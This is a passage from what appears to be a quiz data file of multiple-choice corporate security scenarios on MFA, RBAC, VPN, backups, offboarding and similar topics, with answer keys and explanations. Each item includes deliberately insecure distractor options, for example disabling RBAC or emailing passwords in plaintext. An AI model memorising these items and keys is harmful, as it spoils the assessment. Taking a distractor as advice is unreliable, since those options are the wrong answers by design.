      prompt: "A mobile device management (MDM) policy blocks jailbroken or rooted smartphones from accessing corporate email and Slack.",
      options: [
        "Keep block enforced since root bypasses OS sandbox",
        "Allow rooted phones if the user is careful online",
        "Disable MDM compliance checks during weekends",
        "Let rooted devices sync full offline mail archives"
      ],
      answer: "Keep block enforced since root bypasses OS sandbox",
      why: "Compromised OS integrity exposes corporate tokens and cached data to malicious apps."
    },
    {
      prompt: "A vendor asks for persistent VPN access into your internal corporate LAN to troubleshoot an on-prem appliance once every few months.",
      options: [
        "Deny always-on VPN and use on-demand ZTNA access",
        "Leave their VPN tunnel connected 24/7 all year",
        "Give them unrestricted Layer 2 access to all VLANs",
        "Disable idle session timeouts on vendor VPNs"
      ],
      answer: "Deny always-on VPN and use on-demand ZTNA access",
      why: "Standing vendor VPN tunnels allow third-party breaches to pivot directly into your internal network."
    },
    {
      prompt: "An employee requests access to a sensitive HR investigation folder because they are friends with one of the witnesses.",
      options: [
        "Deny access based on need-to-know and conflict",
        "Grant temporary read-only access for 24 hours",
        "Share screenshots of folder contents via chat",
        "Add them to the HR Legal group for one week"
      ],
      answer: "Deny access based on need-to-know and conflict",
      why: "Access to confidential investigations must be restricted strictly to authorized HR/Legal personnel."
    },
    {
      prompt: "A software team builds a new internal admin portal and wants to rely on 'obscure URL paths' (`/admin-secret-9921`) instead of SSO authentication.",
      options: [
        "Reject obscurity and enforce SSO, MFA, and RBAC",
        "Approve if URL path has 20 random characters",
        "Block search engines with robots.txt instead",
        "Allow access from any IP without authentication"
      ],
      answer: "Reject obscurity and enforce SSO, MFA, and RBAC",
      why: "URLs leak via browser history, Referer headers, and proxy logs; proper authentication and authorization are mandatory."
    },
    {
      prompt: "A helpdesk agent asks for permission to view all users' MFA bypass codes in plain text at any time without logging.",
      options: [
        "Restrict MFA recovery with audit logs and alerts",
        "Display plaintext MFA seeds on helpdesk home",
        "Allow unlogged MFA resets for any phone caller",
        "Disable user alerts when MFA methods change"
      ],
      answer: "Restrict MFA recovery with audit logs and alerts",
      why: "Auditing and alerting users whenever MFA changes helps detect unauthorized account takeover immediately."
    },
    {
      prompt: "A company wants to retain firewall and authentication logs for incident investigations and SOC 2 compliance.",
      options: [
        "Forward to immutable SIEM with 90d hot / 1y cold",
        "Keep logs only in local server RAM for 24 hours",
        "Allow local admins to edit or delete SIEM logs",
        "Turn off authentication logging to save disk"
      ],
      answer: "Forward to immutable SIEM with 90d hot / 1y cold",
      why: "Centralized, tamper-resistant log retention ensures evidence survives host compromise and meets compliance standards."
    },
    {
      prompt: "An employee plugs a personal USB thumb drive found at a conference into their work laptop to see what files are on it.",
      options: [
        "Block USB storage via policy and give to Security",
        "Open all files on the USB drive to find owner",
        "Copy USB files onto a shared company file drive",
        "Disable antivirus scanning on removable media"
      ],
      answer: "Block USB storage via policy and give to Security",
      why: "Unknown USB drives frequently carry malware or BadUSB keystroke-injection payloads."
    },
    {
      prompt: "A developer creates a new public GitHub repository for an open-source utility and asks who should have `Admin` permissions on the repo.",
      options: [
        "Limit Admin to two maintainers with 2FA and rules",
        "Give Admin rights to all external contributors",
        "Disable 2FA requirements for repo maintainers",
        "Allow direct force-pushes to the main branch"
      ],
      answer: "Limit Admin to two maintainers with 2FA and rules",
      why: "Protecting open-source maintainer accounts and `main` branches prevents supply-chain repository hijacking."
    },
    {
      prompt: "A finance system requires dual approval for wire transfers, but one manager tries to approve a request using their subordinate's unlocked workstation.",
      options: [
        "Block violation and require distinct auth sessions",
        "Allow since both managers work in same group",
        "Disable dual-control when managers sit nearby",
        "Share one approval token across finance team"
      ],
      answer: "Block violation and require distinct auth sessions",
      why: "Dual authorization requires two independent identities and devices to prevent single-point fraud."
    },
    {
      prompt: "Your organization uses Role-Based Access Control (RBAC), and a user accumulates 14 different AD security groups over 6 years across 4 departments.",
      options: [
        "Run access review to strip stale legacy groups",
        "Leave all 14 groups attached for seniority",
        "Use their account as template for new hires",
        "Add them to Domain Admins so nothing breaks"
      ],
      answer: "Run access review to strip stale legacy groups",
      why: "Regular recertification eliminates accumulated privilege creep over an employee's tenure."
    },
    {
      prompt: "A production server requires automated nightly backups to cloud object storage. How should backup permissions be configured to protect against ransomware?",
      options: [
        "Use write-only access with Object Lock immutability",
        "Give server full s3:DeleteBucket permissions",
        "Store backups on an unlocked mapped SMB drive",
        "Disable object versioning on the backup bucket"
      ],
      answer: "Use write-only access with Object Lock immutability",
      why: "Immutable, append-only backups ensure ransomware on a compromised host cannot wipe its own recovery points."
    },
    {
      prompt: "A security analyst notices an employee logging into corporate VPN from two different continents within 10 minutes.",
      options: [
        "Revoke sessions, force MFA/reset, and investigate",
        "Ignore because VPNs always cause IP jumps",
        "Whitelist both countries permanently in SSO",
        "Disable Impossible Travel detection alerts"
      ],
      answer: "Revoke sessions, force MFA/reset, and investigate",
      why: "Impossible travel strongly indicates stolen session cookies or compromised credentials unless verified as authorized VPN routing."
    },
    {
      prompt: "A SaaS platform offers SCIM automated user provisioning integrated with your company's Identity Provider (Okta/Entra ID).",
      options: [
        "Enable SCIM to automate onboarding and offboarding",
        "Manage all SaaS user accounts in spreadsheets",
        "Leave terminated HR staff active in SaaS apps",
        "Disable SSO and use local passwords everywhere"
      ],
      answer: "Enable SCIM to automate onboarding and offboarding",
      why: "SCIM automation closes the offboarding gap where terminated users retain access to downstream SaaS apps."
    },
    {
      prompt: "An engineer asks to exempt a legacy Windows Server 2012 box from security patching because they are worried a reboot might break an old app.",
      options: [
        "Require risk sign-off, isolation, and WAF rules",
        "Grant permanent verbal patch exemption today",
        "Expose the unpatched server directly to internet",
        "Disable endpoint monitoring on legacy server"
      ],
      answer: "Require risk sign-off, isolation, and WAF rules",
      why: "Unpatchable legacy systems require documented risk sign-off, strict isolation, and compensating controls."
    },
    {
      prompt: "A developer builds a customer-facing password reset feature. Which flow is most secure?",
      options: [
        "Send single-use random token with generic reply",
        "Email the user's existing password in plaintext",
        "Use sequential reset URL like /reset?id=10045",
        "Reset password to Welcome2026! automatically"
      ],
      answer: "Send single-use random token with generic reply",
      why: "Single-use high-entropy tokens prevent token guessing and account enumeration."
    },
    {
      prompt: "A new third-party SaaS vendor will process sensitive employee health and benefits data (ePHI).",
      options: [
        "Run Vendor Risk Assessment and sign HIPAA BAA",
        "Upload employee spreadsheet immediately to start",
        "Skip security review if vendor offers free trial",
        "Send employee SSNs over unencrypted email"
      ],
      answer: "Run Vendor Risk Assessment and sign HIPAA BAA",
      why: "Third-party risk management and legal agreements (BAA/DPA) are required before transmitting regulated data."
    },
    {
      prompt: "An administrator configures session timeout settings for an internal financial web portal.",
      options: [
        "Enforce 15 to 30 min idle and max session limits",
        "Keep user sessions logged in forever until exit",
        "Store permanent tokens inside localStorage",
        "Keep old sessions active after password resets"
      ],
      answer: "Enforce 15 to 30 min idle and max session limits",
      why: "Bounded session lifetimes limit the window of opportunity if a session token is hijacked or a terminal is left unattended."
    },
    {
      prompt: "A user asks why they cannot reuse their last 10 corporate passwords when setting a new password.",
      options: [
        "History rules stop cycling back to exposed keys",
        "Active Directory crashes if a hash repeats",
        "Old passwords consume extra network bandwidth",
        "Password reuse is actually recommended practice"
      ],
      answer: "History rules stop cycling back to exposed keys",
      why: "Enforcing password history stops users from alternating between two favorite passwords."
    },
    {
      prompt: "Your security team sets up role-based access in a multi-tenant SaaS application. What must be verified on every backend API request?",
      options: [
        "Server-side check of user role and tenant ID",
        "Check only that user holds a valid login cookie",
        "Rely on hiding admin buttons in frontend UI",
        "Trust tenant_id sent in unverified client header"
      ],
      answer: "Server-side check of user role and tenant ID",
      why: "Enforcing tenant isolation and RBAC server-side prevents cross-tenant data leaks and privilege escalation."
    },
    {
      prompt: "An employee is moving from full-time staff to a part-time external advisory role.",
      options: [
        "Disable staff login and issue scoped advisor ID",
        "Keep full-time internal account active forever",
        "Let them keep corporate laptop admin rights",
        "Grant broad access to all internal Slack rooms"
      ],
      answer: "Disable staff login and issue scoped advisor ID",
      why: "Employment classification changes require clean account lifecycle transitions to prevent lingering insider access."
    },
    {
      prompt: "A security policy prohibits using production customer databases in lower development/testing environments.",
      options: [
        "Use synthetic or anonymized datasets in dev/stage",
        "Copy live prod database to developer laptops",
        "Allow unmasked PII in staging with verbal OK",
        "Host the staging database without authentication"
      ],
      answer: "Use synthetic or anonymized datasets in dev/stage",
      why: "Dev/staging environments have weaker access controls and wider access; using production PII there creates major breach exposure."
    },
    {
      prompt: "A DevOps engineer configures Kubernetes RBAC for a monitoring agent that only needs to read pod metrics.",
      options: [
        "Bind narrow ClusterRole for get/list on pods",
        "Bind built-in cluster-admin role to agent",
        "Grant create and delete across all namespaces",
        "Disable RBAC authorization on API server"
      ],
      answer: "Bind narrow ClusterRole for get/list on pods",
      why: "Scoping Kubernetes RBAC to read-only metrics prevents a compromised monitoring pod from taking over the cluster."
    },
    {
      prompt: "An employee receives an email asking them to verify their corporate identity by sending a photo of their employee badge and driver's license.",
      options: [
        "Deny and report; never email ID photos out",
        "Reply with photos of both IDs immediately",
        "Post the badge photo in public Slack channel",
        "Send only the driver's license photo instead"
      ],
      answer: "Deny and report; never email ID photos out",
      why: "Attackers use stolen badge/ID photos to impersonate employees during helpdesk social engineering calls."
    },
    {
      prompt: "Your organization implements Zero Trust Network Access (ZTNA) instead of traditional flat perimeter VPN access.",
      options: [
        "Verify identity, MFA, and device per app session",
        "Trust every device plugged into office Ethernet",
        "Remove authentication from internal web apps",
        "Allow unmanaged devices onto corporate subnet"
      ],
      answer: "Verify identity, MFA, and device per app session",
      why: "Zero Trust eliminates implicit trust based on network location and enforces continuous per-session verification."
    },
    {
      prompt: "A system administrator creates a local backup admin account on 200 Windows servers using the exact same password.",
      options: [
        "Deploy Windows LAPS for unique rotated passwords",
        "Keep same password across all 200 servers",
        "Store shared password in plaintext SYSVOL script",
        "Disable local administrator logon auditing"
      ],
      answer: "Deploy Windows LAPS for unique rotated passwords",
      why: "Shared local admin passwords let an attacker who compromises one machine pivot laterally across all 200 servers."
    },
    {
      prompt: "A cloud architect configures IAM policies using Attribute-Based Access Control (ABAC) tags such as `Project=Alpha` and `Env=Staging`.",
      options: [
        "Match user attributes to locked resource tags",
        "Let any user modify resource tags freely",
        "Remove tag conditions from prod IAM policies",
        "Grant wildcard * access when tags are missing"
      ],
      answer: "Match user attributes to locked resource tags",
      why: "ABAC scales least privilege dynamically using verified identity and resource tags (provided tag modification is locked down)."
    },
    {
      prompt: "An employee reports that their corporate smartphone was stolen while traveling.",
      options: [
        "Revoke SSO tokens, suspend MDM, and remote wipe",
        "Wait two weeks to see if phone is returned",
        "Only change their desktop wallpaper remotely",
        "Leave email sync active to track the thief"
      ],
      answer: "Revoke SSO tokens, suspend MDM, and remote wipe",
      why: "Revoking tokens and wiping the MDM container protects corporate email, Slack, and authenticator sessions."
    },
    {
      prompt: "A database security policy requires masking credit card numbers in customer support screens so agents only see the last 4 digits (`****-****-****-4821`).",
      options: [
        "Mask PAN server-side before sending API response",
        "Send full 16-digit PAN and hide with CSS stars",
        "Log full credit card numbers in debug files",
        "Let agents toggle full card view without logs"
      ],
      answer: "Mask PAN server-side before sending API response",
      why: "Masking in the frontend UI still exposes full card numbers in browser DevTools network responses; masking must happen server-side."
    },
    {
      prompt: "A team asks to disable Multi-Factor Authentication on a service account because automated scripts cannot tap a phone push prompt.",
      options: [
        "Use non-interactive managed identity or cert",
        "Use a human user account with MFA turned off",
        "Hardcode a static password that never expires",
        "Allow interactive console logins from any IP"
      ],
      answer: "Use non-interactive managed identity or cert",
      why: "Non-human workloads should use managed identities or short-lived certificates and be blocked from interactive human sign-ins."
    },
    {
      prompt: "A security audit discovers 12 former employees still have active accounts in a third-party marketing SaaS tool not connected to SSO.",
      options: [
        "Deprovision all 12 and enforce SSO + SCIM",
        "Leave them active until annual license renewal",
        "Reset all 12 passwords to one shared login",
        "Ignore shadow SaaS accounts during offboarding"
      ],
      answer: "Deprovision all 12 and enforce SSO + SCIM",
      why: "Unfederated SaaS tools are a frequent blind spot during offboarding; centralizing via SSO/SCIM prevents orphaned access."
    },
    {
      prompt: "An engineer wants to push emergency hotfix code directly to production servers over SSH without going through Git or CI/CD.",
      options: [
        "Deny SSH edits and use peer-reviewed CI/CD",
        "Allow manual live edits on prod when busy",
        "Disable Git commit signing permanently",
        "Turn off configuration drift detection"
      ],
      answer: "Deny SSH edits and use peer-reviewed CI/CD",
      why: "Even emergency hotfixes must flow through version control and peer review to prevent unreviewed regressions or backdoors."
    },
    {
      prompt: "A user asks why their account was automatically locked after 5 failed login attempts within 2 minutes.",
      options: [
        "Lockout thresholds slow online brute-force",
        "Server ran out of RAM storing timestamps",
        "Lockouts trigger when Caps Lock is enabled",
        "Account lockouts should be off everywhere"
      ],
      answer: "Lockout thresholds slow online brute-force",
      why: "Rate-limiting and progressive lockouts protect accounts against rapid online password brute-forcing."
    },
    {
      prompt: "A compliance framework requires quarterly access reviews for all privileged roles (Domain Admins, Cloud Admins, Database Admins).",
      options: [
        "Require manager sign-off removing stale admins",
        "Auto-approve all privileged users each quarter",
        "Let admins certify their own privileged access",
        "Skip reviews if no breaches occurred recently"
      ],
      answer: "Require manager sign-off removing stale admins",
      why: "Independent periodic review of high-privilege groups is a foundational governance control in SOC 2, ISO 27001, and PCI-DSS."
    },
    {
      prompt: "A developer builds an internal API that returns user profile data and asks whether authentication alone is enough.",
      options: [
        "No, enforce per-request role and object authz",
        "Yes, any logged-in user can query any user ID",
        "Authorization is only needed for admin UIs",
        "Checking authz once at login covers all calls"
      ],
      answer: "No, enforce per-request role and object authz",
      why: "Authentication verifies identity, while per-request authorization prevents IDOR/BOLA horizontal and vertical privilege escalation."
    },
    {
      prompt: "A company adopts a 'Clean Desk and Clear Screen' security policy across all office locations.",
      options: [
        "Lock screens when away and lock paper files",
        "Leave printed payroll reports on desks overnight",
        "Tape Wi-Fi passwords on conference whiteboards",
        "Leave visitor badges uncollected at front desk"
      ],
      answer: "Lock screens when away and lock paper files",
      why: "Physical security controls prevent shoulder surfing, tailgating theft, and exposure of printed sensitive records."
    },
    {
      prompt: "An employee receives a browser prompt asking to save their corporate SSO password inside an unmanaged personal Google Chrome profile.",
      options: [
        "Block personal sync and use enterprise vault",
        "Save corporate passwords in personal Chrome",
        "Store SSO passwords in a Desktop text file",
        "Share browser profiles with family at home"
      ],
      answer: "Block personal sync and use enterprise vault",
      why: "Personal browser sync exposes corporate passwords to home devices and commodity info-stealer malware."
    },
    {
      prompt: "A security architect reviews a new microservice architecture and sees internal services communicating over plain HTTP inside the cluster.",
      options: [
        "Enforce mutual TLS (mTLS) between services",
        "Leave internal HTTP unencrypted behind firewall",
        "Pass shared API keys in URL query strings",
        "Disable service workload identity certificates"
      ],
      answer: "Enforce mutual TLS (mTLS) between services",
      why: "Zero Trust applies inside the network too: mTLS prevents lateral sniffing and spoofing between microservices."
    },
    {
      prompt: "A user asks to install a cracked/pirated copy of paid video editing software on their corporate laptop to save budget.",
      options: [
        "Deny strictly due to trojan and legal risks",
        "Allow if user runs antivirus on torrent file",
        "Approve software cracks for creative staff",
        "Disable EDR temporarily while installing crack"
      ],
      answer: "Deny strictly due to trojan and legal risks",
      why: "Cracked software routinely bundles backdoors and info-stealers while creating legal copyright liability."
    },
    {
      prompt: "Your security team configures Conditional Access rules for corporate cloud applications.",
      options: [
        "Block Tor/proxies and require MFA + compliant PC",
        "Allow logins from any country without MFA",
        "Exempt executive accounts from Conditional rules",
        "Disable risk-based sign-in detection policies"
      ],
      answer: "Block Tor/proxies and require MFA + compliant PC",
      why: "Risk-based Conditional Access stops credential stuffing and token replay from anomalous networks."
    },
    {
      prompt: "An employee notices a stranger tailgating behind them through a badge-controlled data center door without scanning a badge.",
      options: [
        "Challenge politely, require badge, alert Security",
        "Hold the data center door open to be polite",
        "Ignore tailgating if person wears business suit",
        "Lend them your own employee badge for today"
      ],
      answer: "Challenge politely, require badge, alert Security",
      why: "Enforcing one-badge-per-entry prevents physical tailgating breaches into restricted facilities."
    },
    {
      prompt: "A security policy defines 'Data Retention and Disposal' rules for retired corporate hard drives and SSDs.",
      options: [
        "Use NIST 800-88 sanitization or shred with cert",
        "Throw old hard drives into regular office trash",
        "Run quick format and resell drives online",
        "Leave retired drives in unlocked storage room"
      ],
      answer: "Use NIST 800-88 sanitization or shred with cert",
      why: "Quick formatting leaves recoverable data; certified sanitization or destruction prevents data recovery from retired media."
    },
    {
      prompt: "A senior engineer proposes giving every employee read-only access to the security incident response Slack channel during live breaches.",
      options: [
        "Restrict live IR channels on need-to-know basis",
        "Broadcast live breach IOCs and users all-staff",
        "Post active attacker IOCs on public status page",
        "Invite external vendors into live IR war-room"
      ],
      answer: "Restrict live IR channels on need-to-know basis",
      why: "Confidential incident communications prevent tipping off a potentially compromised insider or leaking sensitive legal/forensic details."
    }
  ]
};
